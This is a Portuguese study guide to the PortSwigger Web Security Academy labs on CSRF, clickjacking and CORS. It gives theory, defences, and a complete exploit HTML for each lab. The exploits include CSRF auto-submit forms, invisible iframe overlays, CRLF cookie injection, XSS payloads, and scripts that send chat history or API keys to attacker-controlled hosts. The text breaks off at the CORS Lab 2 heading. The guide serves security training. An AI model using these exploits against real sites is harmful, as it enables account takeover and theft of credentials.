# Segurança Web Client-Side — Cobertura Completa PortSwigger Web Security Academy

> Referência técnica de segurança ofensiva cobrindo CSRF, Clickjacking, CORS, DOM-based Vulnerabilities e WebSockets.
> Fonte: https://portswigger.net/web-security
> Idioma: Português | Atualizado: Abril 2026

---

## Sumário

1. [CSRF — Cross-Site Request Forgery](#1-csrf--cross-site-request-forgery)
2. [Clickjacking](#2-clickjacking)
3. [CORS — Cross-Origin Resource Sharing](#3-cors--cross-origin-resource-sharing)
4. [DOM-based Vulnerabilities](#4-dom-based-vulnerabilities)
5. [WebSockets](#5-websockets)
6. [Referências e Recursos Externos](#6-referências-e-recursos-externos)

---

---

# 1. CSRF — Cross-Site Request Forgery

---

## Teoria

### O que é CSRF?

Cross-Site Request Forgery (também conhecido como CSRF ou XSRF) é uma vulnerabilidade de segurança web que permite que um atacante **induza usuários a executar ações que não pretendem realizar**. O ataque explora a confiança que o servidor tem no navegador autenticado da vítima.

Diferente do XSS, que explora a confiança do usuário no site, o CSRF explora a confiança do **site no navegador do usuário**.

### Três Condições Necessárias

Para um ataque CSRF funcionar, **três requisitos precisam estar presentes simultaneamente**:

| # | Condição | Descrição |
|---|----------|-----------|
| 1 | **Ação relevante** | Existe uma ação que o atacante quer induzir: mudança de e-mail, senha, permissões, transferência de fundos |
| 2 | **Autenticação via cookie** | A aplicação depende **exclusivamente** de cookies de sessão para identificar o usuário (sem mecanismos secundários de verificação) |
| 3 | **Parâmetros previsíveis** | Os parâmetros da requisição sensível são conhecidos ou facilmente adivinháveis pelo atacante |

### Como o Ataque Funciona

```
1. Vítima faz login em banco.com → recebe cookie de sessão
2. Vítima visita site-malicioso.com (controlado pelo atacante)
3. Site malicioso contém formulário ou script que dispara POST para banco.com/transferir
4. O navegador inclui automaticamente os cookies de sessão → banco.com processa a requisição
5. Transferência é realizada sem consentimento da vítima
```

### Impacto

- Alteração de endereço de e-mail ou senha da conta
- Transferências financeiras não autorizadas
- Modificação de dados de perfil
- Comprometimento total da conta (especialmente com usuários admin)
- Em aplicações críticas: execução de ações administrativas sem conhecimento do usuário

---

## Defesas e Seus Bypasses

### 1. Tokens CSRF

**O que é:** Valor único, imprevisível e secreto gerado pelo servidor para cada sessão. Deve ser incluído em requisições sensíveis e validado pelo servidor.

**Requisitos de um token seguro:**
- Alta entropia (mínimo 128 bits)
- Vinculado à sessão específica do usuário
- Transmitido via campo de formulário oculto ou header HTTP (nunca via cookie)
- Validado em **toda** requisição de mudança de estado

**Falhas comuns de implementação que permitem bypass:**
- Validação depende do método HTTP (só valida em POST, não em GET)
- Valida apenas se o token está presente (aceitando ausência total)
- Token não vinculado à sessão do usuário
- Token vinculado a cookie separado da sessão
- Token duplicado no cookie (double submit) sem verificação server-side

### 2. SameSite Cookies

**O que é:** Atributo de cookie que controla quando ele é incluído em requisições cross-site.

| Valor | Comportamento |
|-------|---------------|
| `Strict` | Cookie nunca enviado em requisições cross-site |
| `Lax` | Cookie enviado apenas em GETs de navegação top-level (padrão Chrome desde 2021) |
| `None` | Cookie enviado em todas as requisições (requer `Secure`) |

**Técnicas de bypass SameSite:**
- **Lax via method override:** Usar `?_method=POST` em requisição GET para enganar o backend
- **Lax via navegação top-level:** `document.location = 'https://alvo.com/acao?param=valor'`
- **Strict via redirect client-side:** Explorar redirecionamentos JavaScript no mesmo domínio
- **Strict via sibling domain:** XSS em subdomínio irmão que é considerado "same-site"
- **Janela de 2 minutos (Lax):** Chrome permite cookies sem SameSite explícito em POST top-level por 2 minutos após criação

### 3. Validação via Referer Header

**O que é:** Verificar se a requisição origina do próprio domínio através do header `Referer`.

**Bypasses:**
- **Omissão do Referer:** `<meta name="referrer" content="never">` força o navegador a não enviar o header
- **Subdomínio malicioso:** `http://vulnerable-site.com.attacker.com/csrf` — verificação ingênua passa
- **Domínio na query string:** `http://attacker.com/csrf?vulnerable-site.com` — presença simples passa
- **Header Referrer-Policy:** Adicionar `Referrer-Policy: unsafe-url` no exploit para enviar URL completa

---

## Labs de CSRF

---

### Lab 1 — CSRF Vulnerability with No Defenses
**Nível:** Apprentice  
**Objetivo:** Criar exploit que altere o endereço de e-mail da vítima  
**Credenciais de teste:** `wiener:peter`

**Análise:** A aplicação aceita POST para `/my-account/change-email` com apenas o parâmetro `email`. Não há tokens CSRF, validação de Referer nem restrições SameSite. Qualquer formulário externo pode disparar a ação.

**Exploit HTML completo:**
```html
<!-- Hospedar no exploit server e entregar à vítima -->
<html>
  <body>
    <form method="POST" 
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Passos:**
1. Fazer login com `wiener:peter` e capturar a requisição de mudança de e-mail no Burp
2. Confirmar ausência de token CSRF no corpo da requisição
3. Substituir `SEU-LAB-ID` pelo ID do seu lab
4. Hospedar no exploit server → "Store" → "Deliver exploit to victim"

---

### Lab 2 — CSRF Where Token Validation Depends on Request Method
**Nível:** Practitioner  
**Objetivo:** Criar exploit CSRF que altere e-mail da vítima bypassando token via mudança de método

**Análise:** A aplicação valida o token CSRF apenas em requisições POST. Ao converter para GET, a validação é completamente ignorada. Isso permite CSRF passando os parâmetros via query string.

**Verificação no Burp:**
```
# Requisição original (bloqueada com token errado):
POST /my-account/change-email
csrf=TOKEN_ERRADO&email=teste@teste.com
→ Resposta: 400 Invalid CSRF token

# Requisição convertida para GET (aceita sem token):
GET /my-account/change-email?email=teste@teste.com
→ Resposta: 302 Redirection (sucesso!)
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <form action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email"
          method="GET">
      <input type="hidden" name="email" value="pwned@attacker.com">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Passos:**
1. No Burp Repeater, capturar POST de mudança de e-mail
2. Clicar com botão direito → "Change request method" para converter para GET
3. Remover o parâmetro `csrf` da query string
4. Confirmar que a requisição GET funciona sem token
5. Montar exploit e entregar à vítima

---

### Lab 3 — CSRF Where Token Validation Depends on Token Being Present
**Nível:** Practitioner  
**Objetivo:** Bypass de CSRF removendo completamente o parâmetro de token

**Análise:** A aplicação valida o token CSRF apenas **se ele estiver presente**. Se o parâmetro `csrf` for completamente removido da requisição, a validação não ocorre e a ação é aceita. Modificar o valor do token resulta em erro; removê-lo completamente não.

**Verificação no Burp:**
```
# Com token inválido → rejeita:
POST /my-account/change-email
csrf=VALOR_ERRADO&email=teste@teste.com
→ 400 Invalid CSRF token

# Sem parâmetro csrf → aceita:
POST /my-account/change-email
email=teste@teste.com
→ 302 (sucesso)
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <!-- Observe: sem campo csrf algum -->
    <form method="POST"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Passos:**
1. Interceptar requisição POST de mudança de e-mail
2. Tentar modificar o token → confirmar erro
3. Remover **completamente** o parâmetro `csrf` → confirmar sucesso
4. Montar exploit sem campo csrf e entregar à vítima

---

### Lab 4 — CSRF Where Token Is Not Tied to User Session
**Nível:** Practitioner  
**Objetivo:** Usar token CSRF de uma conta para atacar outra conta

**Análise:** A aplicação gera tokens CSRF válidos que não estão vinculados a nenhuma sessão específica. Um token obtido de uma conta (wiener) pode ser reutilizado em outra conta (carlos). A validação verifica apenas se o token existe no "pool" de tokens válidos, não se pertence à sessão atual.

**Fluxo de exploração:**
```
1. Atacante faz login como wiener → obtém token CSRF válido
2. Atacante não consome o token (não faz a ação de mudança)
3. Atacante embute esse token no exploit
4. Vítima (carlos) acessa o exploit → token do atacante é aceito para a sessão da vítima
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <form method="POST"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
      <!-- Token obtido da própria conta do atacante (wiener) -->
      <input type="hidden" name="csrf" value="TOKEN_CSRF_DO_ATACANTE_AQUI">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Passos:**
1. Fazer login como `wiener:peter`
2. Navegar para página de mudança de e-mail → abrir o formulário
3. Copiar o valor do token CSRF do campo oculto (sem submeter o formulário)
4. Fazer logout
5. Inserir o token capturado no exploit e entregar à vítima

---

### Lab 5 — CSRF Where Token Is Tied to Non-Session Cookie
**Nível:** Practitioner  
**Objetivo:** Explorar CSRF injetando cookie do atacante na vítima via header injection

**Análise:** A aplicação usa dois cookies separados:
- `session` — vincula o usuário à sessão
- `csrfKey` — vincula o token CSRF (mas **não** está ligado à sessão)

Um par válido `csrfKey` + `csrf` de uma conta pode ser usado para atacar outra conta, desde que o cookie `csrfKey` do atacante seja injetado no navegador da vítima.

**Vetor de injeção de cookie:** A função de busca reflete o termo pesquisado no header `Set-Cookie` da resposta, permitindo injetar cookies via CRLF injection:

```
GET /?search=test%0d%0aSet-Cookie:%20csrfKey=CHAVE_DO_ATACANTE%3b%20SameSite=None
→ Resposta inclui:
Set-Cookie: csrfKey=CHAVE_DO_ATACANTE; SameSite=None
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <form id="csrf-form" method="POST"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
      <!-- Token CSRF obtido da conta do atacante (par com csrfKey abaixo) -->
      <input type="hidden" name="csrf" value="SEU_TOKEN_CSRF">
    </form>

    <!-- 
      Imagem que força a vítima a fazer requisição à rota de busca,
      injetando o cookie csrfKey do atacante no domínio alvo.
      Após carregar (com onerror pois a "imagem" não existe), 
      submete o formulário com o token do atacante.
    -->
    <img src="https://SEU-LAB-ID.web-security-academy.net/?search=x%0d%0aSet-Cookie:%20csrfKey=SEU_CSRF_KEY%3b%20SameSite=None"
         onerror="document.getElementById('csrf-form').submit()">
  </body>
</html>
```

**Passos:**
1. Fazer login como `wiener:peter`
2. No Burp, capturar POST de mudança de e-mail e anotar valores de `csrfKey` (cookie) e `csrf` (parâmetro)
3. Testar CRLF injection na busca para confirmar injeção de cookie
4. Montar exploit com os valores do atacante e entregar à vítima

---

### Lab 6 — CSRF Where Token Is Duplicated in Cookie
**Nível:** Practitioner  
**Objetivo:** Bypass do padrão "double submit cookie" via injeção de cookie arbitrário

**Análise:** A aplicação usa o padrão inseguro de "double submit": valida que o parâmetro `csrf` no body seja igual ao cookie `csrf`, **sem verificar** se qualquer um deles é legítimo. Um atacante pode injetar um valor arbitrário em ambos e a validação passa.

**Fluxo:**
```
Aplicação espera: cookie csrf == parâmetro csrf no body
Atacante injeta: cookie csrf=FAKE via CRLF injection
Atacante envia: parâmetro csrf=FAKE no formulário
Resultado: FAKE == FAKE → validação passa
```

**Exploit HTML completo:**
```html
<html>
  <body>
    <form id="csrfForm"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email"
          method="POST">
      <input type="hidden" name="email" value="pwned@attacker.com">
      <!-- Valor falso que combinará com o cookie injetado -->
      <input type="hidden" name="csrf" value="VALOR_FALSO_123">
    </form>

    <!-- Injeta cookie csrf=VALOR_FALSO_123 via CRLF injection na busca -->
    <img src="https://SEU-LAB-ID.web-security-academy.net/?search=x%0d%0aSet-Cookie:%20csrf=VALOR_FALSO_123%3b%20SameSite=None"
         onerror="document.getElementById('csrfForm').submit()">
  </body>
</html>
```

**Passos:**
1. Interceptar requisição de mudança de e-mail — confirmar padrão double submit
2. Testar CRLF injection no endpoint de busca
3. Escolher qualquer valor para `csrf` (ex: `abc123`)
4. Montar exploit que injeta cookie `csrf=abc123` E envia parâmetro `csrf=abc123`

---

### Lab 7 — SameSite Lax Bypass via Method Override
**Nível:** Practitioner  
**Objetivo:** Contornar SameSite Lax usando override de método HTTP via parâmetro `_method`

**Análise:** O endpoint de mudança de e-mail não tem tokens CSRF e usa SameSite=Lax (padrão do Chrome). O SameSite Lax permite cookies em GETs de navegação top-level. O framework aceita um parâmetro `_method=POST` em requisições GET para simular POST no backend, permitindo enviar dados de forma cross-site.

**Por que funciona:**
- SameSite Lax permite cookies em `GET` top-level navigation
- `document.location = 'https://alvo.com/...'` conta como navegação top-level
- O backend interpreta `_method=POST` como um POST real
- Resultado: cookies incluídos + ação POST executada

**Exploit HTML completo:**
```html
<html>
  <body>
    <script>
      // Navegação top-level: cookies SameSite=Lax são incluídos
      // _method=POST engana o backend
      document.location = "https://SEU-LAB-ID.web-security-academy.net/my-account/change-email?email=pwned%40attacker.com&_method=POST";
    </script>
  </body>
</html>
```

**Passos:**
1. Confirmar ausência de tokens na requisição de mudança de e-mail
2. No Burp Repeater, testar GET com `?email=teste@teste.com&_method=POST`
3. Verificar que o e-mail foi alterado (resposta 302)
4. Montar exploit com `document.location` e entregar à vítima

---

### Lab 8 — SameSite Strict Bypass via Client-Side Redirect
**Nível:** Practitioner  
**Objetivo:** Contornar SameSite=Strict explorando um gadget de redirecionamento JavaScript no mesmo site

**Análise:** O formulário de e-mail não usa tokens CSRF, mas os cookies são SameSite=Strict — bloqueando qualquer requisição cross-site. No entanto, a página `/post/comment/confirmation` usa JavaScript para redirecionar com base no parâmetro `postId`, e esse parâmetro é vulnerável a path traversal.

**Por que funciona:**
- SameSite=Strict bloquearia uma requisição direta do exploit server
- Mas o exploit aponta para o próprio domínio alvo (`/post/comment/confirmation`)
- Essa requisição inicial é same-site → cookies incluídos
- O JavaScript do servidor redireciona para o endpoint de mudança de e-mail
- O redirecionamento client-side **não é** cross-site → cookies continuam incluídos
- A mudança de e-mail é executada com a sessão da vítima

**Exploit HTML completo:**
```html
<html>
  <body>
    <script>
      /*
       * Visitamos uma página do PRÓPRIO site alvo.
       * O parâmetro postId é injetável com path traversal.
       * O JS da página redireciona para /my-account/change-email
       * Todos os cookies SameSite=Strict são incluídos pois é same-site.
       * %26 = & (codificado para manter dentro do parâmetro postId)
       */
      document.location = "https://SEU-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40attacker.com%26submit=1";
    </script>
  </body>
</html>
```

**Passos:**
1. Explorar a página de confirmação de comentário no Burp — identificar redirecionamento JavaScript
2. Testar path traversal: `?postId=1/../../my-account/change-email?email=teste@teste.com&submit=1`
3. Confirmar que o e-mail foi alterado (o cookie SameSite=Strict foi incluído pois é same-site)
4. Montar exploit com `document.location` e entregar à vítima

---

### Lab Bônus — SameSite Strict Bypass via Sibling Domain (CSWSH)
**Nível:** Practitioner  
**Objetivo:** Usar XSS em subdomínio irmão para contornar SameSite=Strict e realizar Cross-Site WebSocket Hijacking

**Análise:** O chat usa WebSocket sem tokens CSRF no handshake. Os cookies são SameSite=Strict, mas o domínio `cms-LAB-ID.web-security-academy.net` é um subdomínio irmão — mesma "site" (eTLD+1), então requisições de lá são **same-site**. O parâmetro `username` nesse CMS é vulnerável a XSS refletido.

**Exploit HTML completo:**
```html
<script>
  // Passo 1: Criar o payload CSWSH como string
  var cswshPayload = `
    var ws = new WebSocket('wss://SEU-LAB-ID.web-security-academy.net/chat');
    ws.onopen = function() {
      ws.send("READY");
    };
    ws.onmessage = function(event) {
      fetch('https://SEU-COLABORADOR.oastify.com', {
        method: 'POST',
        mode: 'no-cors',
        body: event.data
      });
    };
  `;

  // Passo 2: Injetar via XSS no subdomínio irmão (same-site)
  // Os cookies SameSite=Strict são incluídos pois a origem é same-site
  document.location = "https://cms-SEU-LAB-ID.web-security-academy.net/login?username="
    + encodeURIComponent("<script>" + cswshPayload + "<\/script>")
    + "&password=x";
</script>
```

**Passos:**
1. Identificar o endpoint WebSocket `/chat` e confirmar ausência de tokens no handshake
2. Confirmar XSS no parâmetro `username` do CMS irmão
3. Configurar Burp Collaborator para receber os dados exfiltrados
4. Montar exploit e entregar à vítima — o histórico do chat (com credenciais) chega ao Collaborator

---

### Referências Adicionais CSRF

- https://portswigger.net/web-security/csrf
- https://portswigger.net/web-security/csrf/bypassing-token-validation
- https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions
- https://portswigger.net/web-security/csrf/bypassing-referer-based-defenses
- https://portswigger.net/web-security/csrf/xss-vs-csrf

---
---

# 2. Clickjacking

---

## Teoria

### O que é Clickjacking?

Clickjacking (também chamado de UI Redressing) é um **ataque baseado em interface** no qual um usuário é enganado para clicar em conteúdo de um site legítimo oculto, enquanto acredita estar clicando em outro elemento em um site isca.

O ataque usa iframes invisíveis sobrepostos a elementos de decoy para capturar cliques do usuário e direcioná-los a ações não intencionadas no site alvo.

### Anatomia do Ataque

```
Site Malicioso (visível para usuário)     Site Legítimo (invisível, z-index maior)
┌──────────────────────────────────┐     ┌──────────────────────────────────┐
│                                  │     │  [Formulário de mudança de email] │
│   [GANHE R$ 1.000 CLICANDO AQUI] │  ←  │  Email: [           ]             │
│                    [CLIQUE AQUI] │     │                    [SALVAR]       │
└──────────────────────────────────┘     └──────────────────────────────────┘
         Usuário clica aqui ↑ ←──────────── Na verdade clica em [SALVAR]
```

### Estrutura CSS do Ataque

```css
/* iframe transparente (site alvo) - camada superior */
#target_website {
  position: relative;
  width: 500px;
  height: 700px;
  opacity: 0.00001;   /* invisível para o usuário */
  z-index: 2;         /* acima do decoy */
}

/* site decoy (visível) - camada inferior */
#decoy_website {
  position: absolute;
  z-index: 1;
}
```

### Técnicas Variantes

| Variante | Descrição |
|----------|-----------|
| **Formulário pré-preenchido** | URL do iframe inclui parâmetros GET para preencher campos automaticamente |
| **Múltiplos passos** | Sequência de iframes/cliques para ações que requerem confirmação |
| **Clickjacking + DOM XSS** | URL do iframe contém payload XSS executado ao clicar |
| **Likejacking** | Sobrepor botão de Like/compartilhamento para amplificação social |

---

## Defesas Contra Clickjacking

### 1. X-Frame-Options Header

```http
X-Frame-Options: DENY            # bloqueia todo framing
X-Frame-Options: SAMEORIGIN      # permite apenas do mesmo domínio
X-Frame-Options: ALLOW-FROM https://dominio-confiavel.com  # permite domínio específico
```

**Limitação:** `ALLOW-FROM` não é suportado por todos os navegadores modernos.

### 2. Content Security Policy (CSP) — frame-ancestors

```http
Content-Security-Policy: frame-ancestors 'none';           # bloqueia todo framing
Content-Security-Policy: frame-ancestors 'self';           # apenas mesmo domínio
Content-Security-Policy: frame-ancestors https://confiavel.com;  # domínio específico
```

**Vantagem sobre X-Frame-Options:** Mais flexível e suportado por navegadores modernos.

### 3. Frame Busting Scripts (Limitado)

```javascript
// Técnica client-side fraca — facilmente contornável
if (window.top !== window.self) {
  window.top.location = window.self.location;
}
```

**Bypass:** O atributo `sandbox` do HTML5 desativa scripts:
```html
<iframe sandbox="allow-forms" src="..."></iframe>
<!-- sandbox sem allow-scripts desativa frame-busting, mas permite forms -->
```

---

## Labs de Clickjacking

---

### Lab 1 — Basic Clickjacking with CSRF Token Protection
**Nível:** Apprentice  
**Objetivo:** Enganar vítima para clicar em "Delete account" sobreposto ao decoy "Click me"  
**Credenciais:** `wiener:peter`

**Análise:** A página `/my-account` contém um botão "Delete account" protegido por token CSRF. No entanto, o clickjacking não precisa forjar a requisição — usa o clique legítimo do usuário autenticado (com token CSRF válido) em sessão real.

**Exploit HTML completo:**
```html
<style>
  iframe {
    position: relative;
    width: 500px;
    height: 700px;
    opacity: 0.0001;   /* invisível (use 0.1 para calibrar posição) */
    z-index: 2;
  }
  div {
    position: absolute;
    top: 300px;        /* ajustar para alinhar com botão "Delete account" */
    left: 60px;
    z-index: 1;
    color: red;
    font-size: 20px;
  }
</style>
<div>Click me</div>
<iframe src="https://SEU-LAB-ID.web-security-academy.net/my-account"></iframe>
```

**Calibração:**
1. Definir `opacity: 0.5` inicialmente para ver iframe sobreposto ao decoy
2. Ajustar valores de `top` e `left` até o botão "Delete account" do iframe coincidir com o texto "Click me"
3. Mudar opacity para `0.0001` antes de entregar à vítima

---

### Lab 2 — Clickjacking with Form Input Data Prefilled from URL Parameter
**Nível:** Apprentice  
**Objetivo:** Enganar vítima a submeter formulário de mudança de e-mail com valor pré-preenchido

**Análise:** A página de mudança de e-mail aceita pré-preenchimento via parâmetro GET na URL do iframe. Isso permite que o atacante defina o e-mail alvo sem precisar que o usuário o digite.

**Exploit HTML completo:**
```html
<style>
  iframe {
    position: relative;
    width: 700px;
    height: 500px;
    opacity: 0.0001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 445px;        /* ajustar para coincidir com botão "Update email" */
    left: 80px;
    z-index: 1;
    font-size: 24px;
    color: #28a745;
    font-weight: bold;
  }
</style>
<div>Click me</div>
<!-- email pré-preenchido via parâmetro GET na URL do iframe -->
<iframe src="https://SEU-LAB-ID.web-security-academy.net/my-account?email=pwned@attacker.com">
</iframe>
```

**Passos:**
1. Abrir `/my-account?email=teste@teste.com` para confirmar pré-preenchimento
2. Montar iframe com o e-mail do atacante já preenchido
3. Calibrar posição do decoy sobre o botão de submit

---

### Lab 3 — Clickjacking with a Frame Buster Script
**Nível:** Practitioner  
**Objetivo:** Contornar script frame-buster usando `sandbox="allow-forms"`

**Análise:** O site alvo tem um script frame-buster que detecta quando está dentro de um iframe e redireciona para si mesmo. O atributo `sandbox` do HTML5 sem `allow-scripts` desativa JavaScript do iframe, neutralizando o frame-buster. Com `allow-forms` ainda é possível submeter formulários.

**Exploit HTML completo:**
```html
<style>
  iframe {
    position: relative;
    width: 700px;
    height: 500px;
    opacity: 0.0001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 385px;        /* ajustar para coincidir com botão alvo */
    left: 80px;
    z-index: 1;
    font-size: 24px;
    font-weight: bold;
  }
</style>
<div>Click me</div>
<!--
  sandbox="allow-forms":
    - DESATIVA scripts (frame-buster neutralizado)
    - PERMITE submissão de formulários (ação do clickjacking funciona)
  Parâmetro email pré-preenchido na URL
-->
<iframe sandbox="allow-forms"
        src="https://SEU-LAB-ID.web-security-academy.net/my-account?email=pwned@attacker.com">
</iframe>
```

**Passos:**
1. Tentar iframe normal → confirmar que frame-buster redireciona
2. Adicionar `sandbox="allow-forms"` → confirmar que iframe carrega corretamente
3. Calibrar posição e entregar à vítima

---

### Lab 4 — Exploiting Clickjacking Vulnerability to Trigger DOM-based XSS
**Nível:** Practitioner  
**Objetivo:** Combinar clickjacking com DOM XSS para executar `alert()` no contexto da vítima

**Análise:** A aplicação tem uma funcionalidade de feedback em `/feedback` que é vulnerável a DOM XSS. O campo `name` é injetado no DOM sem sanitização. Ao combinar o payload XSS na URL do iframe com clickjacking, o clique da vítima submete o formulário com o payload malicioso.

**Exploit HTML completo:**
```html
<style>
  iframe {
    position: relative;
    width: 700px;
    height: 750px;
    opacity: 0.0001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 610px;        /* ajustar para coincidir com botão "Submit feedback" */
    left: 80px;
    z-index: 1;
    font-size: 24px;
    font-weight: bold;
    color: red;
  }
</style>
<div>Click me</div>
<!--
  URL do iframe inclui:
  - name: payload XSS que executa print()
  - email, subject, message: valores válidos para passar validação do formulário
-->
<iframe src="https://SEU-LAB-ID.web-security-academy.net/feedback?name=<img src=1 onerror=print()>&email=x@x.com&subject=x&message=x">
</iframe>
```

**Passos:**
1. Identificar endpoint de feedback vulnerável a DOM XSS no parâmetro `name`
2. Confirmar XSS visitando URL com payload diretamente
3. Montar iframe com payload XSS + calibrar posição do decoy sobre botão "Submit"
4. Entregar à vítima — o clique submete o formulário e executa o XSS

---

### Lab 5 — Multistep Clickjacking
**Nível:** Practitioner  
**Objetivo:** Enganar vítima em dois cliques consecutivos (deletar conta + confirmar)

**Análise:** A exclusão da conta requer dois cliques:
1. Clicar em "Delete account"
2. Confirmar na dialog de confirmação ("Yes")

O exploit usa múltiplos elementos de decoy posicionados sequencialmente para capturar ambos os cliques.

**Exploit HTML completo:**
```html
<style>
  iframe {
    position: relative;
    width: 500px;
    height: 700px;
    opacity: 0.0001;
    z-index: 2;
  }
  /* Primeiro decoy: "Click me first" alinhado com botão "Delete account" */
  #decoy1 {
    position: absolute;
    top: 330px;
    left: 50px;
    z-index: 1;
    font-size: 20px;
    font-weight: bold;
    color: blue;
  }
  /* Segundo decoy: "Click me next" alinhado com botão de confirmação */
  #decoy2 {
    position: absolute;
    top: 285px;
    left: 200px;
    z-index: 1;
    font-size: 20px;
    font-weight: bold;
    color: red;
  }
</style>

<div id="decoy1">Click me first</div>
<div id="decoy2">Click me next</div>
<iframe src="https://SEU-LAB-ID.web-security-academy.net/my-account"></iframe>
```

**Passos:**
1. Mapear a sequência de cliques necessária para deletar conta
2. Calibrar posição do `#decoy1` sobre "Delete account"
3. Após o primeiro clique, o modal de confirmação aparece — calibrar `#decoy2` sobre "Yes"
4. Testar com `opacity: 0.5` para calibrar e `opacity: 0.0001` para entregar

---

### Referências Adicionais Clickjacking

- https://portswigger.net/web-security/clickjacking
- https://portswigger.net/web-security/clickjacking/lab-basic-csrf-protected
- https://portswigger.net/web-security/clickjacking/lab-frame-buster-script

---
---

# 3. CORS — Cross-Origin Resource Sharing

---

## Teoria

### Same-Origin Policy (SOP)

A Política de Mesma Origem (SOP) é a espinha dorsal da segurança web client-side. Ela restringe como documentos e scripts de uma origem podem interagir com recursos de outra origem.

**Definição de "origem":** `protocolo + domínio + porta`

```
https://loja.com:443  ≠  http://loja.com:443   (protocolo diferente)
https://loja.com:443  ≠  https://api.loja.com:443  (subdomínio diferente)
https://loja.com:443  ≠  https://loja.com:8080  (porta diferente)
```

**O que a SOP permite:** Fazer requisições cross-origin, mas **bloqueia acesso à resposta**.

### O que é CORS?

CORS (Cross-Origin Resource Sharing) é um mecanismo de navegador que **estende a SOP** para permitir que servidores autorizem explicitamente acessos cross-origin específicos.

**Como funciona o fluxo básico:**

```
Cliente                           Servidor
  │                                   │
  │ GET /api/dados                    │
  │ Origin: https://app.exemplo.com   │
  │ ──────────────────────────────→   │
  │                                   │
  │ 200 OK                            │
  │ Access-Control-Allow-Origin: https://app.exemplo.com
  │ Access-Control-Allow-Credentials: true
  │ ←──────────────────────────────   │
  │                                   │
  │ (navegador libera leitura da resposta)
```

### Preflight Requests (Requisições Complexas)

Para métodos não-simples (PUT, DELETE, PATCH) ou headers customizados, o navegador envia uma requisição `OPTIONS` prévia:

```
OPTIONS /api/dados
Origin: https://app.exemplo.com
Access-Control-Request-Method: POST
Access-Control-Request-Headers: Content-Type

→

200 OK
Access-Control-Allow-Origin: https://app.exemplo.com
Access-Control-Allow-Methods: POST, GET
Access-Control-Allow-Headers: Content-Type
Access-Control-Max-Age: 3600
```

---

## Misconfigurações Exploráveis

### 1. Reflexão Dinâmica de Origem (Mais Comum)

O servidor reflete qualquer valor do header `Origin` sem validação:

```http
# Requisição do atacante:
GET /accountDetails
Origin: https://site-malicioso.com

# Resposta vulnerável:
Access-Control-Allow-Origin: https://site-malicioso.com
Access-Control-Allow-Credentials: true
```

**Impacto:** Qualquer domínio pode acessar recursos autenticados.

### 2. Erros em Whitelist com Regex

Validações com regex mal escritas:

```javascript
// Vulnerável: aceita hackersnormal-website.com
if (origin.startsWith('normal-website.com')) allowOrigin(origin);

// Vulnerável: aceita normal-website.com.evil.net
if (origin.endsWith('normal-website.com')) allowOrigin(origin);
```

### 3. Whitelisting de `null`

Situações onde o navegador envia `Origin: null`:
- Páginas carregadas de arquivo local (`file://`)
- Iframes com `sandbox`
- Redirecionamentos cross-origin
- Dados serializados (`data:` URIs)

Se `null` está na whitelist, qualquer iframe sandboxed pode explorar:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="
<script>
  var req = new XMLHttpRequest();
  req.open('get', 'https://alvo-vulneravel.com/dados', true);
  req.withCredentials = true;
  req.onload = function() {
    location = 'https://atacante.com/log?data=' + this.responseText;
  };
  req.send();
</script>"></iframe>
```

### 4. Protocolo Inseguro em Whitelist (Breaking HTTPS)

Servidor HTTPS que confia em subdomínio HTTP:

```
Whitelist: http://stock.loja.com, https://loja.com
↓
Atacante faz MITM no tráfego HTTP para stock.loja.com
Injeta XSS que faz requisição CORS para https://loja.com com credenciais
```

---

## Labs de CORS

---

### Lab 1 — CORS Vulnerability with Basic Origin Reflection
**Nível:** Apprentice  
**Objetivo:** Explorar reflexão de origem para roubar chave API do administrador

**Análise:** O endpoint `/accountDetails` retorna dados sensíveis (incluindo chave API) e reflete qualquer `Origin` no header `Access-Control-Allow-Origin` com `Access-Control-Allow-Credentials: true`.

**Verificação no Burp Repeater:**
```http
GET /accountDetails HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Origin: https://site-qualquer.com
Cookie: session=SEU_COOKIE

→

HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://site-qualquer.com
Access-Control-Allow-Credentials: true
{"username":"wiener","email":"...","apikey":"CHAVE_SECRETA"}
```

**Exploit HTML completo (hospedar no exploit server):**
```html
<html>
  <body>
    <script>
      var req = new XMLHttpRequest();

      req.onload = function() {
        // Exfiltrar resposta completa para o log do exploit server
        location = 'https://SEU-EXPLOIT-SERVER-ID.exploit-server.net/log?data='
                   + encodeURIComponent(this.responseText);
      };

      req.open('GET', 'https://SEU-LAB-ID.web-security-academy.net/accountDetails', true);
      req.withCredentials = true;  // inclui cookies de sessão da vítima
      req.send();
    </script>
  </body>
</html>
```

**Passos:**
1. Login como `wiener:peter` → observar requisição AJAX para `/accountDetails`
2. No Burp Repeater, adicionar `Origin: https://qualquer.com` → confirmar reflexão
3. Hospedar exploit no exploit server
4. "Store" → "View exploit" (testar localmente) → "Deliver exploit to victim"
5. Acessar log do exploit server → localizar `apikey` da vítima

---

### Lab 2 — CORS Vulnerability with Trusted Null Origin
**Nível:** Apprentice  
**Objetivo:** Explorar whitelist de origem `null` usando iframe sandboxed

